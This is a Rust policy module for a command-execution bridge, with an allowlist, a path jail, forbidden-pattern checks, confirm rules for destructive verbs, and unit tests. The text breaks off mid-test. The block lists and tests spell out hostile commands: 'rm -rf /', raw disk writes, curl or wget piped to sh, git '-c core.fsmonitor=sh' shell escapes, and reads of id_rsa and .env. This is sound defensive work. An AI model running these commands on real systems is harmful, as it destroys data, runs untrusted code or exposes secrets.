//! Policy engine: executable allowlist, path jail, forbidden patterns and confirm rules.
//!
//! Default deny. Every check is pure (no process execution), so the server and the CLI
//! `policy` command share the same decisions and unit tests cover them directly.

use std::collections::BTreeSet;
use std::fs;
use std::path::{Component, Path, PathBuf};

/// Executables allowed by default when the allow file is first created.
pub const DEFAULT_ALLOW: &[&str] = &["systemctl", "docker", "git", "gh", "cargo", "hermes", "journalctl"];

/// Never allowed, even if listed in the allow file: a bridge that runs a shell defeats itself.
pub const FORBIDDEN_COMMANDS: &[&str] = &[
    "sh", "bash", "zsh", "dash", "fish", "ksh", "csh", "tcsh", "ash", "busybox", "env", "xargs", "eval", "exec",
    "sudo", "su", "doas", "pkexec", "shutdown", "reboot", "poweroff", "halt", "init", "telinit",
];

/// Human-readable forbidden pattern names (also returned by GET /policy).
pub const FORBIDDEN_PATTERNS: &[&str] = &[
    "rm -rf / (recursive delete of / or /*)",
    "mkfs* (filesystem formatting)",
    "dd of=/dev/* (raw device write)",
    "curl/wget piped to sh/bash",
    "chmod 777 / chmod 0777",
    "shutdown / reboot / poweroff / halt",
    "shell executables (sh, bash, zsh, dash, env, xargs, ...)",
    "sudo / su / doas",
];

/// Destructive verbs that require `confirm: true` in the request.
pub const CONFIRM_RULES: &[&str] = &[
    "systemctl stop|restart|try-restart|reload-or-restart|force-reload|disable|mask|kill",
    "docker rm|rmi|kill|stop|prune (also container/image/volume/network/system/builder subforms)",
    "docker compose down|rm|kill",
    "git push --force|-f|--force-with-lease*",
    "git reset --hard",
    "git clean -f|--force|-fd|-fx|-fdx",
    "git branch -D, git tag -d, git stash drop|clear, git filter-branch",
    "gh repo delete, gh release delete",
    "cargo publish, cargo yank",
    "journalctl --vacuum-*",
];

const MAX_ARGS: usize = 64;
const MAX_ARG_BYTES: usize = 4096;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Confirm(&'static str),
    Refuse { code: &'static str, reason: String },
}

#[derive(Debug, Clone)]
pub struct Policy {
    pub allow: BTreeSet<String>,
    pub allowed_roots: Vec<PathBuf>,
    pub denied_roots: Vec<PathBuf>,
}

impl Policy {
    /// Load the allow file (one executable name per line; `#` comments). Missing = defaults.
    /// A file that exists but has no entries means deny everything (the file is authoritative).
    pub fn load(allow_file: &Path, home: &Path) -> Result<Policy, String> {
        let allow = if allow_file.is_file() {
            let text = fs::read_to_string(allow_file).map_err(|e| format!("read {}: {e}", allow_file.display()))?;
            parse_allow(&text)?
        } else {
            DEFAULT_ALLOW.iter().map(|s| s.to_string()).collect()
        };
        Ok(Policy::with_allow(allow, home))
    }

    pub fn with_allow(allow: BTreeSet<String>, home: &Path) -> Policy {
        let mut allowed_roots = Vec::new();
        for rel in ["projects", ".hermes"] {
            let p = home.join(rel);
            if let Ok(c) = fs::canonicalize(&p) {
                if c.is_dir() && !allowed_roots.contains(&c) {
                    allowed_roots.push(c);
                }
            }
        }
        let mut denied_roots = Vec::new();
        for rel in [".ssh", ".gnupg"] {
            let p = home.join(rel);
            if let Ok(c) = fs::canonicalize(&p) {
                denied_roots.push(c);
            } else {
                denied_roots.push(p);
            }
        }
        Policy {
            allow,
            allowed_roots,
            denied_roots,
        }
    }

    pub fn allow_list(&self) -> Vec<String> {
        self.allow.iter().cloned().collect()
    }

    /// Validate argv shape, executable allowlist, forbidden patterns and confirm rules.
    /// Does not resolve/check cwd (see `resolve_cwd`).
    ///
    /// The decision comes from the reused verified-core Rattle validator (process boundary,
    /// VC1 ARGV wire) with the pure-Rust twin (`check_argv_twin`) as fallback.
    pub fn check_argv(&self, argv: &[String], confirm: bool) -> Decision {
        use crate::verified_wire::WireDecision;
        let wire = crate::rattle_core::check_argv_wire(&self.allow, argv, confirm);
        let early = match &wire {
            WireDecision::Refuse(code) => matches!(
                *code,
                "invalid_argv" | "forbidden_command" | "not_allowed" | "forbidden_pattern"
            ),
            _ => false,
        };
        if !early {
            if let Some(reason) = local_extra_forbidden(argv) {
                return refuse("forbidden_pattern", &reason);
            }
        }
        match wire {
            WireDecision::Allow => Decision::Allow,
            WireDecision::Confirm(reason) => Decision::Confirm(reason),
            WireDecision::Refuse(code) => refusal_decision(code, argv),
        }
    }

    /// Check filesystem paths named in argv against the same jail as `cwd`.
    ///
    /// Allowlisted tools take paths as arguments (`git -C DIR`, `--git-dir=DIR`, `-v`,
    /// `--out=FILE`, ...). Those paths are resolved against `cwd`, canonicalized (so `..`
    /// and symlinks cannot escape), then required to live under an allowed root and not
    /// touch a sensitive component or denied root.
    pub fn check_scope(&self, argv: &[String], cwd: &Path) -> Decision {
        use crate::rattle_core::JailDecision;
        // Candidate extraction and the path checks run in the HE1 Rattle core; the filesystem
        // canonicalization between them stays here (real filesystem operations never in .rt).
        let candidates = crate::rattle_core::scope_candidates(argv);
        let mut resolved: Vec<String> = Vec::new();
        for piece in candidates {
            let candidate = Path::new(&piece);
            let joined = if candidate.is_absolute() {
                candidate.to_path_buf()
            } else {
                cwd.join(candidate)
            };
            let Ok(canonical) = fs::canonicalize(&joined) else {
                continue;
            };
            resolved.push(canonical.display().to_string());
        }
        let roots: Vec<String> = self.allowed_roots.iter().map(|p| p.display().to_string()).collect();
        let mut denied: Vec<String> = Vec::new();
        for denied_root in &self.denied_roots {
            let dcanon = fs::canonicalize(denied_root).unwrap_or_else(|_| denied_root.clone());
            denied.push(dcanon.display().to_string());
            denied.push(denied_root.display().to_string());
        }
        match crate::rattle_core::jail_check(&resolved, &roots, &denied) {
            JailDecision::Allow => Decision::Allow,
            JailDecision::Sensitive(kind, comp) => {
                refuse("sensitive_path", &crate::rattle_core::sensitive_message(kind, &comp))
            }
            JailDecision::Denied(path) => refuse("jail", &format!("path {path} is inside a denied root")),
            JailDecision::Outside(path) => refuse(
                "jail",
                &format!("path {path} is outside the allowed roots (~/projects, ~/.hermes)"),
            ),
        }
    }

    /// Resolve and check the working directory against the path jail.
    ///
    /// - Relative paths are joined to the default allowed root (`~/projects`).
    /// - The final path is canonicalized, so `..` and symlinks cannot escape.
    /// - It must live under an allowed root and not under `~/.ssh` or `~/.gnupg`.
    /// - Any `.env`/`*.pem`/`.ssh`/`.gnupg` path component is refused.
    pub fn resolve_cwd(&self, cwd: Option<&str>) -> Result<PathBuf, PolicyError> {
        if self.allowed_roots.is_empty() {
            return Err(PolicyError::new(
                403,
                "jail",
                "no allowed roots exist (~/projects, ~/.hermes)",
            ));
        }
        let default_root = self.default_root();
        let candidate = match cwd {
            None => default_root.clone(),
            Some(raw) => {
                match crate::rattle_core::validate_cwd_raw(raw) {
                    crate::rattle_core::CwdRaw::Ok => {}
                    crate::rattle_core::CwdRaw::Empty => {
                        return Err(PolicyError::new(400, "invalid_cwd", "cwd is empty"));
                    }
                    crate::rattle_core::CwdRaw::Control => {
                        return Err(PolicyError::new(400, "invalid_cwd", "cwd contains control characters"));
                    }
                }
                let p = Path::new(raw);
                if p.is_absolute() {
                    p.to_path_buf()
                } else {
                    default_root.join(p)
                }
            }
        };
        let canonical = fs::canonicalize(&candidate)
            .map_err(|e| PolicyError::new(400, "invalid_cwd", format!("cwd {}: {e}", candidate.display())))?;
        if !canonical.is_dir() {
            return Err(PolicyError::new(
                400,
                "invalid_cwd",
                format!("cwd {} is not a directory", canonical.display()),
            ));
        }
        let paths = [canonical.display().to_string()];
        let roots: Vec<String> = self.allowed_roots.iter().map(|p| p.display().to_string()).collect();
        let mut denied: Vec<String> = Vec::new();
        for denied_root in &self.denied_roots {
            let dcanon = fs::canonicalize(denied_root).unwrap_or_else(|_| denied_root.clone());
            denied.push(dcanon.display().to_string());
            denied.push(denied_root.display().to_string());
        }
        match crate::rattle_core::jail_check(&paths, &roots, &denied) {
            crate::rattle_core::JailDecision::Allow => {}
            crate::rattle_core::JailDecision::Sensitive(kind, comp) => {
                return Err(PolicyError::new(
                    403,
                    "jail",
                    crate::rattle_core::sensitive_message(kind, &comp),
                ));
            }
            crate::rattle_core::JailDecision::Denied(_) => {
                return Err(PolicyError::new(
                    403,
                    "jail",
                    format!("cwd {} is inside a denied root", canonical.display()),
                ));
            }
            crate::rattle_core::JailDecision::Outside(_) => {
                return Err(PolicyError::new(
                    403,
                    "jail",
                    format!(
                        "cwd {} is outside the allowed roots (~/projects, ~/.hermes)",
                        canonical.display()
                    ),
                ));
            }
        }
        Ok(canonical)
    }

    fn default_root(&self) -> PathBuf {
        // `~/projects` first, else `~/.hermes`, else whatever was found first.
        let preferred = self.allowed_roots.iter().find(|p| p.ends_with("projects"));
        preferred.cloned().unwrap_or_else(|| self.allowed_roots[0].clone())
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PolicyError {
    pub status: u16,
    pub code: &'static str,
    pub message: String,
}

impl PolicyError {
    pub fn new(status: u16, code: &'static str, message: impl Into<String>) -> Self {
        PolicyError {
            status,
            code,
            message: message.into(),
        }
    }
}

fn refuse(code: &'static str, reason: &str) -> Decision {
    Decision::Refuse {
        code,
        reason: reason.to_string(),
    }
}

/// Pure-Rust twin of the verified-core argv decision (the oracle the Rattle core matches).
pub(crate) fn check_argv_twin(allow: &BTreeSet<String>, argv: &[String], confirm: bool) -> Decision {
    if argv.is_empty() {
        return refuse("invalid_argv", "argv is empty");
    }
    if argv.len() > MAX_ARGS {
        return refuse("invalid_argv", &format!("argv has more than {MAX_ARGS} entries"));
    }
    for (i, arg) in argv.iter().enumerate() {
        if arg.is_empty() {
            return refuse("invalid_argv", &format!("argv[{i}] is empty"));
        }
        if arg.len() > MAX_ARG_BYTES {
            return refuse(
                "invalid_argv",
                &format!("argv[{i}] is longer than {MAX_ARG_BYTES} bytes"),
            );
        }
        if arg.chars().any(|c| c.is_control()) {
            return refuse("invalid_argv", &format!("argv[{i}] contains control characters"));
        }
    }
    let base = argv[0].to_ascii_lowercase();
    if argv[0].contains('/') || argv[0].contains('\\') {
        return refuse("invalid_argv", "argv[0] must be a bare executable name, not a path");
    }
    if is_shell_or_forbidden(&base) {
        return refuse("forbidden_command", &format!("executable `{base}` is always forbidden"));
    }
    if !allow.contains(&base) {
        return refuse("not_allowed", &format!("executable `{base}` is not in the allowlist"));
    }
    if let Some(reason) = forbidden_pattern(argv) {
        return refuse("forbidden_pattern", &reason);
    }
    if let Some(reason) = sensitive_arg(argv) {
        return refuse("sensitive_path", &reason);
    }
    if let Some(reason) = needs_confirm(argv) {
        if !confirm {
            return Decision::Confirm(reason);
        }
    }
    Decision::Allow
}

fn refusal_decision(code: &'static str, argv: &[String]) -> Decision {
    let base = argv.first().map(|s| s.to_ascii_lowercase()).unwrap_or_default();
    let reason = match code {
        "invalid_argv" => String::from("argv failed validation"),
        "forbidden_command" => format!("executable `{base}` is always forbidden"),
        "not_allowed" => format!("executable `{base}` is not in the allowlist"),
        "forbidden_pattern" => String::from("argv matches a forbidden pattern"),
        "sensitive_path" => String::from("argument touches a refused secret path"),
        _ => String::from("argv refused"),
    };
    refuse(code, &reason)
}

/// Parse the allowlist file through the HE1 Rattle core (twin fallback). Entries must be bare
/// executable names.
pub fn parse_allow(text: &str) -> Result<BTreeSet<String>, String> {
    crate::rattle_core::parse_allow(text)
}

/// Pure-Rust twin of the allowlist-file parser (the oracle the HE1 core matches).
pub(crate) fn parse_allow_twin(text: &str) -> Result<BTreeSet<String>, (usize, String)> {
    let mut set = BTreeSet::new();
    for (lineno, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if !line
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '+'))
        {
            return Err((lineno + 1, line.to_string()));
        }
        set.insert(line.to_ascii_lowercase());
    }
    Ok(set)
}

pub(crate) fn within(path: &Path, root: &Path) -> bool {
    path == root || path.starts_with(root)
}

fn is_shell_or_forbidden(base: &str) -> bool {
    FORBIDDEN_COMMANDS.contains(&base) || base.starts_with("mkfs")
}

/// Path-component check shared by cwd and argv: refuses ~/.ssh, ~/.gnupg, .env*, *.pem.
/// Kind is `dir`, `env` or `pem`; component is the original-case component text.
pub(crate) fn sensitive_path_twin(path: &Path) -> Option<(&'static str, String)> {
    for comp in path.components() {
        if let Component::Normal(c) = comp {
            let s = c.to_string_lossy();
            let lower = s.to_ascii_lowercase();
            if lower == ".ssh" || lower == ".gnupg" {
                return Some(("dir", s.to_string()));
            }
            if lower == ".env" || lower.starts_with(".env.") {
                return Some(("env", s.to_string()));
            }
            if lower.ends_with(".pem") {
                return Some(("pem", s.to_string()));
            }
        }
    }
    None
}

/// Pure-Rust twin of the HE1 SCOPE candidate extraction (string normalization only).
pub(crate) fn scope_candidates_twin(argv: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    for arg in argv.iter().skip(1) {
        if !arg.starts_with('-') {
            out.push(arg.clone());
        }
        if let Some(rest) = arg.strip_prefix("-C") {
            if !rest.is_empty() && !arg.starts_with("--") {
                out.push(rest.to_string());
            }
        }
        for piece in arg.split(['=', ':', ',']) {
            let piece = piece.trim();
            if !piece.is_empty() && !piece.starts_with('-') {
                out.push(piece.to_string());
            }
        }
    }
    out
}

/// Refuse argv tokens that name secret paths (~/.ssh, ~/.gnupg, .env*, *.pem, private keys).
fn sensitive_arg(argv: &[String]) -> Option<String> {
    for arg in argv.iter().skip(1) {
        let normalized = arg.replace('\\', "/");
        for piece in normalized.split(['=', ':', ',']) {
            let piece = piece.trim();
            if piece.is_empty() {
                continue;
            }
            let lower = piece.to_ascii_lowercase();
            let base = lower.rsplit('/').next().unwrap_or(&lower);
            if base == ".ssh" || base == ".gnupg" || base == ".env" || base.starts_with(".env.") {
                return Some(format!("argument touches a refused secret path: {piece}"));
            }
            if base.ends_with(".pem")
                || base == "id_rsa"
                || base == "id_ed25519"
                || base == "id_ecdsa"
                || base == "authorized_keys"
            {
                return Some(format!("argument touches a refused secret file: {piece}"));
            }
            if piece.contains("/.ssh/")
                || piece.contains("/.gnupg/")
                || lower.starts_with(".ssh/")
                || lower.starts_with(".gnupg/")
            {
                return Some(format!("argument touches a refused secret directory: {piece}"));
            }
        }
    }
    None
}

/// Forbidden command patterns across the whole argv. No shell is used, so these are
/// explicit semantic checks, not string-matching a shell line.
fn forbidden_pattern(argv: &[String]) -> Option<String> {
    let base = argv[0].to_ascii_lowercase();
    let lower: Vec<String> = argv.iter().map(|a| a.to_ascii_lowercase()).collect();
    let joined = lower.join(" ");

    if base.starts_with("mkfs") {
        return Some("mkfs (filesystem formatting) is forbidden".into());
    }
    if matches!(
        base.as_str(),
        "shutdown" | "reboot" | "poweroff" | "halt" | "init" | "telinit"
    ) {
        return Some(format!("`{base}` is forbidden"));
    }
    if base == "dd" && lower.iter().any(|a| a.starts_with("of=/dev/") || a == "of=/dev") {
        return Some("dd writing to /dev/* is forbidden".into());
    }
    if base == "chmod" {
        for a in &lower[1..] {
            if a == "777" || a == "0777" {
                return Some("chmod 777 is forbidden".into());
            }
        }
    }
    if base == "rm" {
        let recursive = lower
            .iter()
            .skip(1)
            .any(|a| a == "--recursive" || (a.starts_with('-') && !a.starts_with("--") && a.contains('r')));
        let targets_root = lower
            .iter()
            .skip(1)
            .any(|a| !a.starts_with('-') && matches!(a.as_str(), "/" | "/*" | "~" | "~/" | "$home" | "${home}"));
        if recursive && targets_root {
            return Some("rm -rf / is forbidden".into());
        }
        if joined.contains("rm -rf /") || joined.contains("rm -fr /") || joined.contains("rm -r -f /") {
            return Some("rm -rf / is forbidden".into());
        }
    }
    if joined.contains("curl | sh")
        || joined.contains("curl |sh")
        || joined.contains("curl|sh")
        || joined.contains("curl | bash")
        || joined.contains("curl |bash")
        || joined.contains("curl|bash")
        || joined.contains("wget | sh")
        || joined.contains("wget |bash")
        || joined.contains("wget|sh")
        || joined.contains("wget | bash")
        || joined.contains("| sh")
        || joined.contains("| bash")
        || joined.contains("|sh")
        || joined.contains("|bash")
    {
        return Some("piping downloads to a shell is forbidden".into());
    }
    if (base == "curl" || base == "wget") && lower[1..].iter().any(|a| a == "sh" || a == "bash" || a == "zsh") {
        return Some("piping downloads to a shell is forbidden".into());
    }
    None
}

/// host-exec-only patterns not present in the reused verified-core validator (git global
/// config/exec overrides). Applied by `check_argv` after the verified-core decision, at
/// forbidden_pattern precedence: it overrides sensitive/confirm/allow but not earlier refusals.
fn local_extra_forbidden(argv: &[String]) -> Option<String> {
    let base = argv[0].to_ascii_lowercase();
    if base == "git" {
        // Global options before the subcommand. `-c`/`--config-env`/`--exec-path` can make
        // git run arbitrary commands (e.g. `core.fsmonitor`), defeating the no-shell rule.
        // git flags are case-sensitive: `-C` (directory) is not `-c` (config).
        let mut i = 1usize;
        while i < argv.len() {
            let a = argv[i].as_str();
            if !a.starts_with('-') {
                break;
            }
            if a.starts_with("-c") && !a.starts_with("--")
                || a == "--config-env"
                || a.starts_with("--config-env=")
                || a == "--exec-path"
                || a.starts_with("--exec-path=")
            {
                return Some("git global config/exec overrides (-c, --config-env, --exec-path) are forbidden".into());
            }
            if matches!(a, "-C" | "--git-dir" | "--work-tree" | "--namespace" | "--super-prefix") {
                i += 2;
                continue;
            }
            i += 1;
        }
    }
    None
}

/// Destructive verbs that need `confirm: true`.
fn needs_confirm(argv: &[String]) -> Option<&'static str> {
    let base = argv[0].to_ascii_lowercase();
    let args: Vec<String> = argv.iter().skip(1).map(|a| a.to_ascii_lowercase()).collect();
    let first_sub = args
        .iter()
        .find(|a| !a.starts_with('-'))
        .map(String::as_str)
        .unwrap_or("");
    match base.as_str() {
        "systemctl" => {
            if matches!(
                first_sub,
                "stop"
                    | "restart"
                    | "try-restart"
                    | "reload-or-restart"
                    | "force-reload"
                    | "disable"
                    | "mask"
                    | "kill"
                    | "poweroff"
                    | "reboot"
                    | "halt"
            ) {
                Some("systemctl stop/restart/disable/mask/kill needs confirm:true")
            } else {
                None
            }
        }
        "docker" => {
            let sub = first_sub;
            let destructive = matches!(sub, "rm" | "rmi" | "kill" | "stop" | "prune");
            if destructive {
                return Some("docker rm/rmi/kill/stop/prune needs confirm:true");
            }
            if matches!(sub, "container" | "image" | "volume" | "network" | "system" | "builder") {
                let next = args
                    .iter()
                    .filter(|a| !a.starts_with('-'))
                    .nth(1)
                    .map(String::as_str)
                    .unwrap_or("");
                if matches!(next, "rm" | "rmi" | "kill" | "stop" | "prune") {
                    return Some("docker rm/rmi/kill/stop/prune needs confirm:true");
                }
            }
            if sub == "compose" {
                let next = args
                    .iter()
                    .filter(|a| !a.starts_with('-'))
                    .nth(1)
                    .map(String::as_str)
                    .unwrap_or("");
                if matches!(next, "down" | "rm" | "kill") {
                    return Some("docker compose down/rm/kill needs confirm:true");
                }
            }
            None
        }
        "git" => {
            let sub = first_sub;
            match sub {
                "push" => {
                    if args
                        .iter()
                        .any(|a| a == "--force" || a == "-f" || a.starts_with("--force-with-lease"))
                    {
                        Some("git push --force needs confirm:true")
                    } else {
                        None
                    }
                }
                "reset" => {
                    if args.iter().any(|a| a == "--hard") {
                        Some("git reset --hard needs confirm:true")
                    } else {
                        None
                    }
                }
                "clean" => {
                    if args
                        .iter()
                        .any(|a| a == "--force" || (a.starts_with('-') && !a.starts_with("--") && a.contains('f')))
                    {
                        Some("git clean -f needs confirm:true")
                    } else {
                        None
                    }
                }
                "branch" => {
                    if args.iter().any(|a| a == "-D" || a == "-d" || a == "--delete") {
                        Some("git branch delete needs confirm:true")
                    } else {
                        None
                    }
                }
                "tag" => {
                    if args.iter().any(|a| a == "-d" || a == "--delete") {
                        Some("git tag delete needs confirm:true")
                    } else {
                        None
                    }
                }
                "stash" => {
                    let next = args.iter().filter(|a| !a.starts_with('-')).nth(1).map(String::as_str);
                    if matches!(next, Some("drop" | "clear")) {
                        Some("git stash drop/clear needs confirm:true")
                    } else {
                        None
                    }
                }
                "filter-branch" => Some("git filter-branch needs confirm:true"),
                _ => None,
            }
        }
        "gh" => {
            if matches!(first_sub, "repo" | "release") {
                let next = args
                    .iter()
                    .filter(|a| !a.starts_with('-'))
                    .nth(1)
                    .map(String::as_str)
                    .unwrap_or("");
                if next == "delete" {
                    return Some("gh repo/release delete needs confirm:true");
                }
            }
            None
        }
        "cargo" => {
            if matches!(first_sub, "publish" | "yank") {
                Some("cargo publish/yank needs confirm:true")
            } else {
                None
            }
        }
        "journalctl" => {
            if args.iter().any(|a| a.starts_with("--vacuum")) {
                Some("journalctl --vacuum-* needs confirm:true")
            } else {
                None
            }
        }
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn args(items: &[&str]) -> Vec<String> {
        items.iter().map(|s| s.to_string()).collect()
    }

    fn policy_with_home(home: &Path, allow: &[&str]) -> Policy {
        let set = allow.iter().map(|s| s.to_string()).collect();
        Policy::with_allow(set, home)
    }

    fn temp_home(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("host-exec-policy-{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("projects/repo")).unwrap();
        fs::create_dir_all(dir.join(".hermes/profiles")).unwrap();
        fs::create_dir_all(dir.join(".ssh")).unwrap();
        fs::create_dir_all(dir.join(".gnupg")).unwrap();
        fs::canonicalize(&dir).unwrap()
    }

    #[test]
    fn default_allow_is_exact() {
        let list: BTreeSet<String> = DEFAULT_ALLOW.iter().map(|s| s.to_string()).collect();
        for name in ["systemctl", "docker", "git", "gh", "cargo", "hermes", "journalctl"] {
            assert!(list.contains(name));
        }
        assert!(!list.contains("sh"));
        assert!(!list.contains("rm"));
    }

    #[test]
    fn allows_allowlisted_command() {
        let home = temp_home("allow");
        let p = policy_with_home(&home, DEFAULT_ALLOW);
        assert_eq!(p.check_argv(&args(&["git", "status"]), false), Decision::Allow);
        assert_eq!(
            p.check_argv(&args(&["systemctl", "--user", "status", "x"]), false),
            Decision::Allow
        );
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn denies_not_allowlisted() {
        let home = temp_home("deny");
        let p = policy_with_home(&home, DEFAULT_ALLOW);
        match p.check_argv(&args(&["ls", "-la"]), false) {
            Decision::Refuse { code, .. } => assert_eq!(code, "not_allowed"),
            other => panic!("expected refuse, got {other:?}"),
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn empty_allow_file_denies_everything() {
        let home = temp_home("emptyallow");
        let p = policy_with_home(&home, &[]);
        assert!(matches!(
            p.check_argv(&args(&["git", "status"]), false),
            Decision::Refuse {
                code: "not_allowed",
                ..
            }
        ));
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn shells_are_refused_even_if_allowlisted() {
        let home = temp_home("shell");
        let p = policy_with_home(&home, &["sh", "bash", "git"]);
        for sh in ["sh", "bash", "zsh"] {
            assert!(matches!(
                p.check_argv(&args(&[sh, "-c", "id"]), false),
                Decision::Refuse {
                    code: "forbidden_command",
                    ..
                }
            ));
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn rejects_path_as_executable() {
        let home = temp_home("pathbin");
        let p = policy_with_home(&home, &["git"]);
        assert!(matches!(
            p.check_argv(&args(&["/usr/bin/git", "status"]), false),
            Decision::Refuse {
                code: "invalid_argv",
                ..
            }
        ));
        assert!(matches!(
            p.check_argv(&args(&["./git", "status"]), false),
            Decision::Refuse {
                code: "invalid_argv",
                ..
            }
        ));
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn argv_validation_shapes() {
        let home = temp_home("shape");
        let p = policy_with_home(&home, &["git"]);
        assert!(matches!(
            p.check_argv(&[], false),
            Decision::Refuse {
                code: "invalid_argv",
                ..
            }
        ));
        assert!(matches!(
            p.check_argv(&args(&["git", ""]), false),
            Decision::Refuse {
                code: "invalid_argv",
                ..
            }
        ));
        let long = "a".repeat(MAX_ARG_BYTES + 1);
        assert!(matches!(
            p.check_argv(&args(&["git", &long]), false),
            Decision::Refuse {
                code: "invalid_argv",
                ..
            }
        ));
        assert!(matches!(
            p.check_argv(&args(&["git", "a\nb"]), false),
            Decision::Refuse {
                code: "invalid_argv",
                ..
            }
        ));
        let many: Vec<String> = std::iter::once("git".to_string())
            .chain((0..MAX_ARGS).map(|i| i.to_string()))
            .collect();
        assert!(matches!(
            p.check_argv(&many, false),
            Decision::Refuse {
                code: "invalid_argv",
                ..
            }
        ));
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn forbidden_patterns_refused() {
        let home = temp_home("patterns");
        let p = policy_with_home(
            &home,
            &[
                "rm",
                "mkfs",
                "mkfs.ext4",
                "dd",
                "curl",
                "wget",
                "chmod",
                "shutdown",
                "reboot",
                "git",
            ],
        );
        let cases: &[&[&str]] = &[
            &["rm", "-rf", "/"],
            &["rm", "-fr", "/"],
            &["rm", "-r", "-f", "/*"],
            &["rm", "--recursive", "--force", "/"],
            &["mkfs.ext4", "/dev/sdb1"],
            &["dd", "if=/dev/zero", "of=/dev/sda"],
            &["curl", "http://x", "|", "sh"],
            &["curl", "http://x|sh"],
            &["wget", "-qO-", "http://x", "|", "bash"],
            &["chmod", "777", "file"],
            &["chmod", "-R", "0777", "dir"],
            &["shutdown", "-h", "now"],
            &["reboot"],
        ];
        for c in cases {
            match p.check_argv(&args(c), true) {
                Decision::Refuse { code, .. } => assert!(
                    matches!(code, "forbidden_pattern" | "forbidden_command"),
                    "{c:?} gave {code}"
                ),
                other => panic!("{c:?} should be refused, got {other:?}"),
            }
        }
    }

    #[test]
    fn git_config_and_exec_overrides_refused() {
        let home = temp_home("gitcfg");
        let p = policy_with_home(&home, &["git"]);
        for c in [
            vec!["git", "-c", "core.fsmonitor=sh", "status"],
            vec!["git", "-c", "core.pager=sh", "log"],
            vec!["git", "--no-pager", "-c", "core.sshCommand=sh", "fetch"],
            vec!["git", "--config-env", "core.fsmonitor=EVIL", "status"],
            vec!["git", "--exec-path=/tmp", "status"],
        ] {
            match p.check_argv(&args(&c), false) {
                Decision::Refuse {
                    code: "forbidden_pattern",
                    ..
                } => {}
                other => panic!("{c:?} should be forbidden, got {other:?}"),
            }
        }
        // Subcommand-level `-c` (e.g. `git commit -c`) is not a global override.
        assert_eq!(
            p.check_argv(&args(&["git", "commit", "-c", "HEAD"]), false),
            Decision::Allow
        );
        let _ = fs::remove_dir_all(&home);
    }

    #[cfg(unix)] // std::os::unix::fs::symlink exists on unix only
    #[test]
    fn scope_jail_checks_argv_paths_and_symlinks() {
        let home = temp_home("scope");
        let p = policy_with_home(&home, DEFAULT_ALLOW);
        let projects = home.join("projects");
        let repo = projects.join("repo");
        let outside = home.join("outside");
        fs::create_dir_all(&outside).unwrap();
        fs::create_dir_all(home.join("other")).unwrap();
        std::os::unix::fs::symlink(&outside, projects.join("outlink")).unwrap();
        std::os::unix::fs::symlink(home.join(".ssh"), projects.join("sshlink")).unwrap();
        assert_eq!(
            p.check_scope(&args(&["git", "-C", "repo", "status"]), &projects),
            Decision::Allow
        );
        assert_eq!(
            p.check_scope(&args(&["git", "-C", repo.to_str().unwrap(), "status"]), &projects),
            Decision::Allow
        );
        for c in [
            vec!["git", "-C", outside.to_str().unwrap(), "status"],
            vec!["git", "-C", "outlink", "status"],
            vec!["git", "-Coutlink", "status"],
            vec!["git", "--git-dir=/etc", "status"],
            vec!["git", "-C", "sshlink", "status"],
            vec!["git", "status", "--", "outlink"],
        ] {
            assert!(
                matches!(p.check_scope(&args(&c), &projects), Decision::Refuse { .. }),
                "{c:?} should be refused"
            );
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn safe_patterns_allowed() {
        let home = temp_home("safe");
        let p = policy_with_home(&home, DEFAULT_ALLOW);
        assert_eq!(
            p.check_argv(&args(&["git", "log", "--oneline", "-n", "5"]), false),
            Decision::Allow
        );
        assert_eq!(
            p.check_argv(&args(&["cargo", "test", "--locked"]), false),
            Decision::Allow
        );
        assert_eq!(
            p.check_argv(&args(&["journalctl", "-u", "hermes-gateway", "-n", "50"]), false),
            Decision::Allow
        );
        // curl without pipe to shell is not in default allow (denied), but with curl allowed it is allowed.
        let p2 = policy_with_home(&home, &["curl", "git"]);
        assert_eq!(
            p2.check_argv(&args(&["curl", "-fsS", "http://127.0.0.1:8786/health"]), false),
            Decision::Allow
        );
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn sensitive_args_refused() {
        let home = temp_home("secretargs");
        let p = policy_with_home(&home, &["git", "cat", "docker"]);
        for c in [
            vec!["git", "status", "--", ".env"],
            vec!["git", "diff", ".env.local"],
            vec!["cat", "server.pem"],
            vec!["cat", "certs/key.PEM"],
            vec!["docker", "run", "-v", "/home/x/.ssh:/ssh", "img"],
            vec!["cat", "/home/x/.gnupg/pubring.kbx"],
            vec!["cat", "id_rsa"],
            vec!["cat", "--file=.env"],
        ] {
            match p.check_argv(&args(&c), false) {
                Decision::Refuse {
                    code: "sensitive_path", ..
                } => {}
                other => panic!("{c:?} should be refused as sensitive, got {other:?}"),
            }
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn destructive_verbs_need_confirm() {
        let home = temp_home("confirm");
        let p = policy_with_home(&home, &["git", "docker", "systemctl", "gh", "cargo", "journalctl"]);
        let destructive: &[&[&str]] = &[
            &["systemctl", "--user", "stop", "hermes"],
            &["systemctl", "restart", "docker"],
            &["systemctl", "disable", "x"],
            &["docker", "rm", "abc"],
            &["docker", "rmi", "abc"],
            &["docker", "kill", "abc"],
            &["docker", "stop", "abc"],
            &["docker", "system", "prune", "-af"],
            &["docker", "compose", "down"],
            &["git", "push", "--force", "origin", "main"],
            &["git", "push", "-f"],
            &["git", "push", "--force-with-lease"],
            &["git", "reset", "--hard", "HEAD~1"],
            &["git", "clean", "-fd"],
            &["git", "branch", "-D", "old"],
            &["git", "tag", "-d", "v0.0.1"],
            &["git", "stash", "drop"],
            &["gh", "repo", "delete", "x/y"],
            &["gh", "release", "delete", "v0.1.0"],
            &["cargo", "publish"],
